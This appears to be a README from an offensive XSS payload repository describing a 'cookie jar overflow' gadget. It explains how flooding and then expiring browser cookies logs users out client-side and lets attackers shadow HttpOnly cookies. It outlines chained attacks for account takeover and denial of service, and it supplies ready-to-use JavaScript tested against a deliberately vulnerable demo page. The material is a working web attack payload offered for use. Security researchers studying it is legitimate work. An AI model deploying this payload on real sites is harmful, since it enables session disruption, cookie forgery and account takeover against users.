# [AUTHN] Cookie Jar Overflow

<p align="justify">This payload terminates the current session with the web application, on the client side (i.e. effectively, logs out the target user's account from the web application; session is NOT terminated on the server side).</p>

<p align="justify">This is achieved by filling the web browser's cookie jar with a large number of junk cookies. Since they are valid, when their number is greater than the limit of the cookie jar (typically, around 300) it will overflow, and the web browser will start to overwrite any existing (legitimate) cookies in the cookie jar with these newly created ones. Once this occurs, the cookie jar is filled only with such junk (but valid) cookies.</p>

<p align="justify">In order to completely clear the cookie jar, the next step is to remove them. This is done by assigning each of them an expiry date with a value in the past. The web browser treats all such cookies as invalid and removes them from the cookie jar. Since it contained only expired cookies, the result of this is an empty cookie jar. From this point onwards, it is possible to create new cookies, as required.</p>

<p align="justify">It should be noted that the described process can be used to manipulate <code>HttpOnly</code> cookies, which are otherwise inaccessible by client-side JavaScript. This is possible because the web browser (by using the described process) overwrites all cookies, including <code>HttpOnly</code> ones. Since the server side only receives the cookie's name and value in a HTTP request's <code>Cookie</code> header (i.e. without any cookie attributes), based on this information, the server side can not differentiate whether a received cookie is assigned <code>HttpOnly</code> or not. This makes it possible to create a cookie on the client side with the same name as a <code>HttpOnly</code> one, and, even though it will not have the <code>HttpOnly</code> attribute set, such a cookie will be accepted by the server side (i.e. accepted as legitimate; under the condition that the cookie exists and its provided value is valid).</p>

Typical use case scenarios:
* login-CSRF + self-XSS chained attacks
    * IMPACT:
        * Sensitive Information Disclosure
            * CVSS-Confidentiality: MEDIUM/HIGH
        * Account Take Over (ATO)
            * CVSS-Confidentiality: MEDIUM/HIGH
            * CVSS-Integrity: MEDIUM/HIGH
* server-side JavaScript payload storage potential
    * idea: deny any user authenticated context
    * IMPACT: DoS (CVSS-Availability: MEDIUM/HIGH)
    * e.g. stored XSS; web cache poisoning + reflected (DOM) XSS
        * frequently navigated (authenticated) page (e.g. main page/home page/dashboard)

## Code

```
function cookieJarOverflow() {
  const cookieJarLimit = 400;        // ADJUST, IF REQUIRED
  const cookieNameBase = 'cookie';   // ADJUST, IF REQUIRED
  let cookiePostfixValid = '=a;';
  const cookiePostfixInvalid = '=a; expires=Thu, 01 Jan 1970 00:00:01 GMT;';
  if (location.protocol == 'https:') {
    cookiePostfixValid += ' Secure;';
  }
  function fillCookieJar(inputCookieJarLimit, inputCookiePostfix) {
    for(let index=0; index<inputCookieJarLimit; index++) {
      document.cookie = cookieNameBase + index + inputCookiePostfix;
    }
  }
  fillCookieJar(cookieJarLimit, cookiePostfixValid);
  fillCookieJar(cookieJarLimit, cookiePostfixInvalid);
  displayLogMsg('COOKIE JAR EMPTIED => GAINED UNAUTHENTICATED CONTEXT');
}
```

## Test Environment

### Web Browsers (20261207)

* [x] Mozilla Firefox 161.0.1 (64-bit)
* [x] Google Chrome 158.0.8127.108 (64-bit)
* [x] Microsoft Edge 158.0.4370.61 (64-bit)

### Vulnerable Page

http://testphp.vulnweb.com/login.php

`test:test`

## Screenshot

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/01_jsGadgets/01_cookieJarOverflow/01_screenshots/cookieJarOverflow_-_logout_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/01_jsGadgets/01_cookieJarOverflow/01_screenshots/cookieJarOverflow_-_logout_-_1-1.png">
    </picture>
  </kbd>
</p>

## Video

https://github.com/user-attachments/assets/935b6dc9-8f95-4d85-9890-59c94c1ffe8c
